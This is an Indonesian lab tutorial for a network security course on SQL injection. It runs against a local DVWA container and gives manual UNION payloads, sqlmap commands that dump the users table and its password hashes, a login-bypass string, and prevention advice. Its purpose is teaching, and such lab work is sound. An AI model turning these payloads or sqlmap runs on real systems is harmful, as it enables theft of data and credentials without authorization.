# 💉 Pertemuan 9: Web Application Security - SQL Injection

## Daftar Isi
0. [Setup Lab (Wajib Dibaca Dulu)](#0-setup-lab-wajib-dibaca-dulu)
1. [Pengantar SQL Injection](#1-pengantar-sql-injection)
2. [Cara Kerja SQL Injection](#2-cara-kerja-sql-injection)
3. [Jenis-Jenis SQL Injection](#3-jenis-jenis-sql-injection)
4. [Hands-On: Setup Lab DVWA (Damn Vulnerable Web App)](#4-hands-on-setup-lab-dvwa-damn-vulnerable-web-app)
5. [Hands-On: Manual Union-Based SQL Injection](#5-hands-on-manual-union-based-sql-injection)
6. [Hands-On: Automated SQL Injection dengan sqlmap](#6-hands-on-automated-sql-injection-dengan-sqlmap)
7. [Deteksi dan Pencegahan](#7-deteksi-dan-pencegahan)
8. [Latihan Mandiri](#8-latihan-mandiri)

---

## 0. Setup Lab (Wajib Dibaca Dulu)

Lab Pertemuan 9, 10, dan 11 memakai **satu compose file yang sama**: `Labs/docker-compose-p9.yml` (2 container: `attacker-web` dan `dvwa-target`). Clone dulu repository-nya kalau belum:

```bash
git clone https://github.com/Muhammad-Ikhwan-Fathulloh/Network-Security-Course-Bank.git
cd Network-Security-Course-Bank/Labs

docker compose -f docker-compose-p9.yml up -d
docker compose -f docker-compose-p9.yml ps
```

Output `ps` harus menunjukkan 2 container `Up`: `attacker-web` dan `dvwa-target`.

### ⚠️ Langkah WAJIB sebelum login DVWA

Database DVWA masih kosong saat container baru dibuat. Kalau langkah ini dilewati, login akan selalu gagal:

1. Buka browser → `http://localhost:8080/setup.php`
2. Scroll ke bawah, klik tombol **Create / Reset Database**
3. Tunggu sampai muncul pesan sukses (tabel-tabel dibuat)
4. Buka `http://localhost:8080/login.php` → login dengan `admin` / `password`
5. Klik menu **DVWA Security** (sidebar kiri) → set level ke **Low** → klik **Submit**

### Install tools di attacker-web (sekali saja)

```bash
docker compose -f docker-compose-p9.yml exec attacker-web bash
apt-get update && apt-get install -y sqlmap curl nmap nikto python3 python3-pip
```

> Image Kali diunduh langsung dari internet saat `apt-get`, jadi proses ini butuh koneksi internet dan memakan waktu ±2-3 menit sekali di awal. Setelah itu tools tetap ada selama container belum dihapus (`down -v`).

### Cleanup setelah selesai praktik

```bash
cd Labs
docker compose -f docker-compose-p9.yml down -v
```

---

## 1. Pengantar SQL Injection

**SQL Injection (SQLi)** adalah kerentanan keamanan web yang memungkinkan penyerang untuk mengganggu query yang dibuat oleh aplikasi ke database. Penyerang biasanya dapat melihat data yang tidak seharusnya mereka akses, atau bahkan mengubah/menghapus data tersebut.

---

## 2. Cara Kerja SQL Injection

SQLi terjadi ketika aplikasi mengambil input pengguna dan menggabungkannya langsung ke dalam query SQL tanpa sanitasi yang benar.

```sql
-- Query Normal di Server
"SELECT * FROM users WHERE id = " + userInput;

-- Jika userInput = 1
SELECT * FROM users WHERE id = 1;

-- Jika userInput = 1 OR 1=1
SELECT * FROM users WHERE id = 1 OR 1=1; -- Menampilkan SEMUA user!
```

---

## 3. Jenis-Jenis SQL Injection

1. **In-band SQLi (Classic)**: Penyerang menggunakan saluran komunikasi yang sama untuk melancarkan serangan dan mengambil hasil (misal: Union-based atau Error-based).
2. **Inferential SQLi (Blind)**: Penyerang tidak bisa melihat data langsung, tapi bisa menyimpulkan data berdasarkan respon server (misal: Boolean-based atau Time-based).
3. **Out-of-band SQLi**: Penyerang menggunakan saluran komunikasi berbeda (misal: DNS atau HTTP request dari database).

---

## 4. Hands-On: Setup Lab DVWA (Damn Vulnerable Web App)

Tujuan: memastikan DVWA siap dipakai sebelum mulai serangan.

**Langkah 4.1 — Pastikan container berjalan**

Dari terminal host, di folder `Labs`:
```bash
docker compose -f docker-compose-p9.yml ps
```
Yang harus terlihat: `attacker-web` dan `dvwa-target` dengan status `Up`.

**Langkah 4.2 — Buat database DVWA (sekali saja)**

1. Buka browser → `http://localhost:8080/setup.php`
2. Scroll ke bawah, klik **Create / Reset Database**
3. Tunggu sampai halaman menampilkan pesan database berhasil dibuat

**Langkah 4.3 — Login**

1. Buka `http://localhost:8080/login.php`
2. Username: `admin` — Password: `password` — klik **Login**
3. Setelah masuk, Anda berada di halaman **Welcome**

**Langkah 4.4 — Set security level ke Low**

1. Klik menu **DVWA Security** di sidebar kiri
2. Pada dropdown **Security Level**, pilih **Low**
3. Klik **Submit**
4. Pastikan teks di pojok kanan atas tertulis `Security Level: low`

**Langkah 4.5 — Buka halaman SQL Injection**

Klik menu **SQL Injection** di sidebar. Akan muncul form dengan kolom **User ID** dan tombol **Submit**.

> **Troubleshooting:**
> - Login gagal terus → ulangi langkah 4.2 (database belum dibuat / sudah ter-reset).
> - Halaman `localhost:8080` tidak terbuka → cek `docker compose -f docker-compose-p9.yml logs dvwa-target`, tunggu beberapa detik sampai muncul "apache2 ... started".
> - Port 8080 sudah dipakai lab lain → matikan lab itu dulu (`docker compose down`) lalu ulangi `up -d`.

---

## 5. Hands-On: Manual Union-Based SQL Injection

Semua payload di bagian ini diketik di kolom **User ID** pada halaman SQL Injection (security Low), lalu klik **Submit**.

> **Catatan:** Karakter `#` dipakai sebagai komentar SQL untuk membuang sisa query asli. Saat mengetik di form, cukup tulis apa adanya. Kalau Anda menaruh payload langsung di URL bar, ganti `#` menjadi `%23`.

**Langkah 5.1 — Mencari titik kerentanan**

1. Ketik `1` lalu Submit → muncul data user dengan First name dan Surname.
2. Ketik `1'` (dengan tanda petik) lalu Submit → muncul error SQL seperti `You have an error in your SQL syntax`.
3. Error itu membuktikan input Anda masuk langsung ke query SQL. Aplikasi rentan.

**Langkah 5.2 — Menentukan jumlah kolom dengan ORDER BY**

Ketik satu per satu lalu Submit:
```sql
1' ORDER BY 1#
1' ORDER BY 2#
1' ORDER BY 3#
```
- `ORDER BY 1` dan `ORDER BY 2` → data tetap muncul normal.
- `ORDER BY 3` → muncul error `Unknown column '3' in 'order clause'`.

Kesimpulan: query asli memiliki **2 kolom**.

**Langkah 5.3 — Mencari kolom yang ditampilkan di layar**

Ketik:
```sql
1' UNION SELECT 1,2#
```
Di layar akan muncul hasil dengan angka `1` dan `2` pada kolom First name dan Surname. Kolom inilah yang bisa kita isi dengan data pilihan kita.

> Kalau yang muncul hanya data user biasa tanpa `1` dan `2`, berarti query UNION Anda tidak dijalankan — cek apakah ada spasi yang hilang dan security level sudah `low`.

**Langkah 5.4 — Mengambil informasi database**

Ketik:
```sql
1' UNION SELECT database(), user()#
```
Yang muncul di layar:
- First name: nama database (`dvwa`)
- Surname: user database yang dipakai aplikasi (contoh: `dvwa@...`)

**Langkah 5.5 — Mengambil daftar tabel**

Ketik:
```sql
1' UNION SELECT table_name, NULL FROM information_schema.tables WHERE table_schema='dvwa'#
```
Akan muncul daftar tabel di database `dvwa`, termasuk `users`.

**Langkah 5.6 — Mengambil kolom tabel users**

Ketik:
```sql
1' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users'#
```
Akan muncul nama kolom seperti `user`, `password`, dll.

**Langkah 5.7 — Mengambil username dan password hash**

Ketik:
```sql
1' UNION SELECT user, password FROM users#
```
Akan muncul daftar username dan hash password (format MD5, contoh `5f4dcc3b5aa765d61d8327deb882cf99` untuk `password`).

> Catat satu hash untuk dibandingkan di Pertemuan 2 (MD5) — hash ini bisa dicocokkan dengan kamus untuk mendapatkan password asli.

---

## 6. Hands-On: Automated SQL Injection dengan sqlmap

`sqlmap` adalah tool open-source yang mendeteksi dan mengeksploitasi celah SQLi secara otomatis.

`sqlmap` mengotomatiskan apa yang sudah Anda lakukan manual di section 5. Karena sqlmap perlu tahu sesi login Anda, kita kirim cookie dari browser.

**Langkah 6.1 — Ambil cookie dari browser**

1. Di browser (sudah login DVWA, security Low), tekan `F12`
2. Buka tab **Application** (Chrome/Edge) atau **Storage** (Firefox)
3. Di panel kiri pilih **Cookies** → `http://localhost:8080`
4. Catat dua nilai:
   - `PHPSESSID` → contoh `k3j4h5...` (acak, tiap login berbeda)
   - `security` → harus `low`

**Langkah 6.2 — Masuk ke container attacker**

Dari folder `Labs` di terminal host:
```bash
docker compose -f docker-compose-p9.yml exec attacker-web bash
```
Prompt berubah menjadi `root@...`, artinya Anda sudah di dalam Kali. Semua perintah 6.3–6.6 dijalankan di sini.

> Dari dalam container, DVWA dipanggil dengan nama service `dvwa-target` (bukan `localhost`), karena keduanya berada di network `web-lab` yang sama.

**Langkah 6.3 — Cek apakah parameter `id` rentan**

Ganti `PHPSESSID_ANDA` dengan nilai dari langkah 6.1:
```bash
sqlmap -u "http://dvwa-target/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=PHPSESSID_ANDA; security=low" --batch
```
Yang harus terlihat di akhir output:
```
sqlmap identified the following injection point(s) with a total of ... HTTP(s) requests:
---
Parameter: id (GET)
    Type: boolean-based blind / error-based / UNION query / time-based blind
```
Artinya sqlmap menemukan parameter `id` rentan.

**Langkah 6.4 — Cek versi database dan web server (banner)**

```bash
sqlmap -u "http://dvwa-target/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=PHPSESSID_ANDA; security=low" --batch --banner
```
Akan muncul baris seperti `back-end DBMS: MySQL ...` dan `banner: '...'`.

**Langkah 6.5 — Lihat daftar database**

```bash
sqlmap -u "http://dvwa-target/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=PHPSESSID_ANDA; security=low" --batch --dbs
```
Akan muncul `available databases [n]:` dengan salah satunya `dvwa`.

**Langkah 6.6 — Dump tabel users**

```bash
sqlmap -u "http://dvwa-target/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=PHPSESSID_ANDA; security=low" --batch -D dvwa -T users --dump
```
Hasil lengkap tersimpan di folder `/root/.local/share/sqlmap/output/dvwa-target/dump/dvwa/users.csv` di dalam container. Tampilkan dengan:
```bash
cat /root/.local/share/sqlmap/output/dvwa-target/dump/dvwa/users.csv
```

> **Troubleshooting:**
> - `target URL content is stable` atau parameter tidak ditemukan → pastikan `security=low` ada di cookie. Level Medium/High sengaja menyulitkan sqlmap.
> - `all tested parameters do not appear to be injectable` → cookie `PHPSESSID` sudah kadaluarsa (biasanya setelah logout). Ambil ulang di langkah 6.1.
> - sqlmap meminta konfirmasi → tambahkan `--batch` agar memakai jawaban default.

---

## 7. Deteksi dan Pencegahan

### 7.1 Prepared Statements (Parameterized Queries)
Ini adalah cara paling efektif. Data pengguna tidak lagi dianggap sebagai bagian dari perintah SQL.

```php
// Contoh PHP PDO - AMAN
$stmt = $pdo->prepare('SELECT * FROM users WHERE email = :email');
$stmt->execute(['email' => $email]);
```

### 7.2 Input Validation & Sanitization
Hanya terima input yang sesuai format (misal: ID harus angka).

### 7.3 Principle of Least Privilege
Database user untuk aplikasi web sebaiknya tidak memiliki akses `root` atau `DROP TABLE`.

---

## 8. Latihan Mandiri

### Latihan 1: Blind SQL Injection

1. Di browser, buka menu **SQL Injection (Blind)** di DVWA (security tetap Low).
2. Masukkan `1` lalu Submit — halaman hanya menampilkan "User ID exists in the database." atau "User ID is MISSING from the database." tanpa data.
3. Coba `1' AND 1=1#` (kondisi benar → "exists") lalu `1' AND 1=2#` (kondisi salah → "MISSING"). Perbedaan respon inilah yang dimanfaatkan Boolean-based blind.
4. Dari container `attacker-web`, jalankan:
```bash
sqlmap -u "http://dvwa-target/vulnerabilities/sqli_blind/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=PHPSESSID_ANDA; security=low" --batch --technique=B --dbs
```
5. Jelaskan di laporan: mengapa sqlmap tetap bisa mengambil nama database padahal halaman tidak menampilkan data?

### Latihan 2: Bypass Login
Cari aplikasi web latihan lain dan coba bypass form login menggunakan `' OR '1'='1`.

---

## 📚 Repository
GitHub: https://github.com/Muhammad-Ikhwan-Fathulloh/Network-Security-Course-Bank

Lab compose: `Labs/docker-compose-p9.yml`
